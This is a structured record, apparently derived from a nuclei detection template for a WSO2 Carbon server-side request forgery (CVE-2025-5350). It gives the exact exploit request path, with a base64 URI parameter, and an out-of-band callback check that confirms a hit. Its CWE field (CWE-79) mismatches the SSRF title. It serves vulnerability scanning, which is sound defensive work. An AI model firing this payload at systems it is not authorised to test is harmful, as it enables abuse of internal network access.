# Slot: 87bfe5dbf1c935da
## Domain
security/nuclei/medium

## Invariant
WSO2 - Server Side Request Forgery

## Context
tags: cve, cve2025, ssrf, wso2, carbon, oast, oob
cwe: CWE-79
provenance: nuclei-templates/http/cves/2025/CVE-2025-5350.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/carbon/admin/jsp/WSRequestXSSproxy_ajaxprocessor.jsp;b=.jar?uri={{uri_b64}}&pattern=%7E&username=%7E&password=%7E&payload=%7E']

## Gate
- dsl part=body values=['contains(interactsh_protocol, "dns") || contains(interactsh_protocol, "http")', 'contains(body, "AxisFault")'] cond=and

## Embedding
6+/06SDy9/bmBQT0/Q4AB/kR/wcKBQnt8Avy+/LPEOX0/hTzBfbzAAMC9vv07gMUBggX/PMaHgAYFwUFBvfUCw8dDd739vj48woNE/D7APXnEAf49vr2GRsT+eMr+u0KGQbwf/L+8vkUAevoBAMOBgrd9P79FOkB+PUjBAn/JBEbHO0L/wkICAb/EgD7//L3+Bf3EPXs9SXiAvYIDgsH9xv0BicCz/seBg7//gfxBPwIEA0G9QvyDQLr4PMQDeXs6AQVDP39/eIqAeYD9voL8/gB+gQEDt739RoMDNn144Pz9v756QIO8QUgIvTSBf4b8wUF9vjtBgoOPvv44AcEEeEA9PoODwUG+QTuF/QGAgQSBx0DEwj98+369AT5+94P+gzmLNz4Jv35/RLt5QEKFP0N+vwQ+/skFAjl7OoY957+Jhrx8RPv3gb0FO36AB0W7A7x+fxKF/4HABIG/vz6E/0N/fsKCPX0CPEJA/gA+yAFAQAA9QUS+PIBCgn0Cw/3

## Metadata
- source: marked
- severity: medium
